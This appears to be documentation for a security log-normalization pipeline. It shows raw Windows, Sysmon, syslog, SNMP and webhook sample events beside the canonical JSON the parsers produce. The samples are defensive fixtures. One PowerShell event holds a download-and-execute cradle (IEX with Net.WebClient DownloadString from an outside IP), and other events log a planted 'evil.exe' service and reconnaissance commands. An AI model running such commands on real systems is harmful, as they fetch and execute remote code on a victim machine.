# Before / After Normalization Examples

Real output from the parsers in `services/parsers/` against the fixtures in
`sample-data/`. Each example shows the raw source and the top-level canonical
fields produced (nulls/empties and `raw_event`/`normalized_json`/`extracted_fields`
omitted for readability — see `canonical-event.schema.v2.json` for the full shape).

Note how every source, however different, lands the same **pivot keys**
(`entity_keys`, `correlation_keys`) so correlation and UEBA work uniformly.

---

## 1. Windows Security — Failed Logon (EventID 4625)

**Before** (`sample-data/windows-events/failed-logons.xml`):
```xml
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System><Provider Name="Microsoft-Windows-Security-Auditing"/>
    <EventID>4625</EventID><TimeCreated SystemTime="2026-07-21T22:10:01.1234567Z"/>
    <Channel>Security</Channel><Computer>WIN10-FIN-042</Computer></System>
  <EventData>
    <Data Name="TargetUserName">jsmith</Data>
    <Data Name="IpAddress">203.0.113.44</Data>
    <Data Name="LogonType">3</Data>
    <Data Name="AuthenticationPackageName">NTLM</Data>
  </EventData>
</Event>
```
**After:**
```json
{ "source_type":"file_import", "source_subtype":"windows_security_evtx",
  "vendor":"microsoft", "product":"windows_security",
  "event_time":"2026-07-21T22:10:01.123456+00:00",
  "severity":"medium", "category":"Authentication", "title":"Failed Logon",
  "host":"WIN10-FIN-042", "user":"jsmith", "target_user":"jsmith",
  "src_ip":"203.0.113.44", "event_id":"4625", "windows_event_id":4625,
  "channel":"Security", "provider":"Microsoft-Windows-Security-Auditing",
  "entity_keys":["user:jsmith","host:WIN10-FIN-042","ip:203.0.113.44"],
  "correlation_keys":["user:jsmith","host:WIN10-FIN-042","ip:203.0.113.44","eventid:4625"] }
```

## 2. Windows System — New Service Installed (EventID 7045)

**Before** (`sample-data/windows-events/system-events.xml`): `<Channel>System</Channel>`,
`ServiceName=EvilSvc`, `ImagePath=C:\Windows\Temp\evil.exe`.
**After** (note `product`/`category` switch to the System channel; `ServiceName`
kept in `extracted_fields`):
```json
{ "source_type":"file_import", "source_subtype":"windows_system_evtx",
  "vendor":"microsoft", "product":"windows_system",
  "severity":"high", "category":"Services", "title":"New Service Installed",
  "host":"WIN10-FIN-042", "user":"SYSTEM", "event_id":"7045", "windows_event_id":7045,
  "channel":"System", "provider":"Service Control Manager",
  "correlation_keys":["user:SYSTEM","host:WIN10-FIN-042","eventid:7045"] }
```

## 3. Windows PowerShell/Operational — Script Block (EventID 4104)

**Before** (`sample-data/windows-events/powershell-operational.xml`): channel
`Microsoft-Windows-PowerShell/Operational`, `ScriptBlockText=IEX (New-Object
Net.WebClient).DownloadString('http://203.0.113.44/a.ps1')`.
**After** (script block surfaced as `command_line` for investigation):
```json
{ "source_type":"file_import", "source_subtype":"windows_powershell_operational",
  "product":"windows_powershell", "severity":"medium", "category":"PowerShell & Scripts",
  "title":"PowerShell Script Block Logging", "host":"WIN10-FIN-042",
  "windows_event_id":4104, "channel":"Microsoft-Windows-PowerShell/Operational",
  "provider":"Microsoft-Windows-PowerShell",
  "command_line":"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.44/a.ps1')" }
```

## 4. Sysmon (future-ready hook) — ProcessCreate (EventID 1) + Network (EventID 3)

**Before** (`sample-data/windows-events/sysmon-events.xml`): channel
`Microsoft-Windows-Sysmon/Operational`; eid 1 has `Image`, `CommandLine`,
`User=CORP\jsmith`; eid 3 has `SourceIp`, `DestinationIp`.
**After** (Sysmon-specific Data names resolved via the universal field map — no
dedicated parser needed):
```json
{ "source_subtype":"windows_sysmon_operational", "product":"windows_sysmon",
  "severity":"info", "category":"Sysmon", "title":"EventID 1",
  "host":"WIN10-FIN-042", "user":"jsmith",
  "process_name":"C:\\Windows\\System32\\cmd.exe",
  "command_line":"cmd.exe /c whoami & net user", "windows_event_id":1 }
```
```json
{ "windows_event_id":3, "product":"windows_sysmon", "user":"jsmith",
  "src_ip":"10.0.0.15", "dst_ip":"203.0.113.44" }
```

## 5. Syslog — RFC5424 with Structured Data

**Before** (`sample-data/syslog/rfc5424-structured.log`):
```
<165>1 2026-07-21T22:23:00.000Z app01.corp.local myapp 8710 ID99 [exampleSDID@32473 iut="3" eventSource="Application" eventID="1011"][origin ip="203.0.113.44"] BOM App failed authentication for user jsmith
```
**After** (PRI→facility/severity decoded; SD parsed into `extracted_fields`; MSG cleaned):
```json
{ "source_type":"syslog", "source_subtype":"syslog_rfc5424", "product":"syslog",
  "event_time":"2026-07-21T22:23:00+00:00", "severity":"low", "category":"Syslog",
  "title":"myapp", "host":"app01.corp.local", "provider":"myapp", "event_id":"ID99",
  "message":"BOM App failed authentication for user jsmith",
  "extracted_fields":{ "facility":20, "syslog_severity":5,
    "structured_data":{ "exampleSDID@32473":{"iut":"3","eventSource":"Application","eventID":"1011"},
                        "origin":{"ip":"203.0.113.44"} } } }
```

## 6. SNMP Trap

**Before** (`sample-data/snmp/trap.json`): `enterprise_oid=1.3.6.1.4.1.9.9.41.2.0.1`,
`agent_addr=10.0.0.9`, `agent_hostname=switch-core-01`, varbind "Configuration changed…".
**After** (severity inferred from varbind keywords; agent → host/src_ip):
```json
{ "source_type":"snmp", "source_subtype":"snmp_trap_v2c", "product":"generic_snmp_trap",
  "severity":"medium", "category":"SNMP Trap", "title":"1.3.6.1.4.1.9.9.41.2.0.1",
  "host":"switch-core-01", "src_ip":"10.0.0.9", "provider":"public",
  "event_id":"1.3.6.1.4.1.9.9.41.2.0.1",
  "correlation_keys":["host:switch-core-01","ip:10.0.0.9","eventid:1.3.6.1.4.1.9.9.41.2.0.1"] }
```

## 7. Webhook / API Alert

**Before** (`sample-data/webhook/alert.json`, first record): `{"timestamp":"2026-07-21T22:16:00Z",
"severity":"high","rule":"EDR: Suspicious PowerShell","hostname":"WIN10-FIN-042",
"username":"jsmith","source_ip":"203.0.113.44","alert_id":"edr-99182"}`.
**After** (vendor field aliases mapped to canonical names; severity normalized):
```json
{ "source_type":"webhook", "source_subtype":"webhook_generic", "product":"generic_webhook",
  "event_time":"2026-07-21T22:16:00+00:00", "severity":"high", "category":"process",
  "title":"EDR: Suspicious PowerShell", "host":"WIN10-FIN-042", "user":"jsmith",
  "src_ip":"203.0.113.44", "event_id":"edr-99182",
  "correlation_keys":["user:jsmith","host:WIN10-FIN-042","ip:203.0.113.44","eventid:edr-99182"] }
```

---

*Regenerate these by running each parser over its fixture and calling
`CanonicalEvent.finalize(tenant_id)` — see `tests/python/` for the exact calls.*
